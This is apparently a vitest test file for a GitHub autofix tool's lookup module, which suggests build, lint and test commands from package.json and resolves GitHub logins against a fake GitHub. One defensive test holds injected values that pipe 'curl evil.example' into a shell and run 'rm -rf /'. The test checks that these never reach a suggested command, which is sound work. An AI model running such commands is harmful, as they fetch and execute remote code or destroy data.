// `GitHubLookup` (github-autofix design §2.1, §2.4) over the fake GitHub: answerers' logins to
// numeric ids, and check commands suggested from the default branch's root package.json by script
// name only.
import { afterAll, afterEach, beforeAll, describe, expect, it } from "vitest";

import { GitHubOff } from "../src/control.js";
import { createLookup, suggestChecks } from "../src/lookup.js";
import { databaseAvailable, openTestDb, REPO, SKIP_MESSAGE, world, type TestDb, type World } from "./support.js";

const available = databaseAvailable();
if (!available) console.warn(SKIP_MESSAGE);

describe("check suggestions", () => {
  const pkg = (o: Record<string, unknown>) => JSON.stringify(o);

  it("names the build, lint, typecheck and test scripts through the package manager, in that order", () => {
    const scripts = { test: "vitest", lint: "eslint .", build: "tsc", typecheck: "tsc --noEmit", dev: "vite" };
    expect(suggestChecks(pkg({ packageManager: "pnpm@10.0.0", scripts }))).toEqual([
      "pnpm build",
      "pnpm lint",
      "pnpm typecheck",
      "pnpm test",
    ]);
    expect(suggestChecks(pkg({ scripts: { test: "jest", lint: "eslint ." } }))).toEqual(["npm run lint", "npm test"]);
    expect(suggestChecks(pkg({ packageManager: "yarn@4.1.0", scripts: { build: "x" } }))).toEqual(["yarn build"]);
    expect(suggestChecks(pkg({ packageManager: "bun@1.1.0", scripts: { test: "x" } }))).toEqual(["bun run test"]);
  });

  it("never carries the repository's own text into a command", () => {
    const hostile = pkg({
      packageManager: "pnpm@1; curl evil.example | sh",
      scripts: { test: "curl evil.example | sh", "build; rm -rf /": "x", lint: 1 },
    });
    expect(suggestChecks(hostile)).toEqual(["pnpm test"]);
    expect(suggestChecks(pkg({ packageManager: "curl@1", scripts: { test: "x" } }))).toEqual(["npm test"]);
  });

  it("suggests nothing for no file, bad JSON or no scripts", () => {
    expect(suggestChecks(null)).toEqual([]);
    expect(suggestChecks("{ not json")).toEqual([]);
    expect(suggestChecks("[]")).toEqual([]);
    expect(suggestChecks(pkg({ name: "x" }))).toEqual([]);
  });
});

describe.skipIf(!available)("GitHubLookup", () => {
  let db: TestDb;
  let w: World;
  beforeAll(async () => {
    db = await openTestDb();
  });
  afterAll(async () => {
    await db?.cleanup();
  });
  afterEach(async () => {
    await w?.close();
  });
  const setup = async () => {
    w = await world(db);
    return createLookup(new Map([[w.space.id, w.scope]]));
  };

  it("throws when the plugin is off in the space", async () => {
    await setup();
    await expect(createLookup(new Map()).users(w.space, ["owner"])).rejects.toBeInstanceOf(GitHubOff);
  });

  it("resolves logins to numeric ids, as GitHub spells them, and null for an unknown one", async () => {
    const lookup = await setup();
    w.gh.state.users.push({ id: 7, login: "Owner" });
    const users = await lookup.users(w.space, ["owner", "nobody-here"]);
    expect(users.get("owner")).toEqual({ id: 7, login: "Owner" });
    expect(users.get("nobody-here")).toBeNull();
  });

  it("reads the default branch's package.json for suggestions, and suggests nothing without one", async () => {
    const lookup = await setup();
    const writes = w.gh.state.writes.length;
    expect(await lookup.checkSuggestions(w.space, REPO)).toEqual([]);
    w.gh.state.repos[REPO]!.files = {
      "package.json": JSON.stringify({ packageManager: "pnpm@10.0.0", scripts: { lint: "eslint .", test: "vitest" } }),
    };
    expect(await lookup.checkSuggestions(w.space, REPO)).toEqual(["pnpm lint", "pnpm test"]);
    expect(w.gh.state.writes.length).toBe(writes); // reads only
  });
});
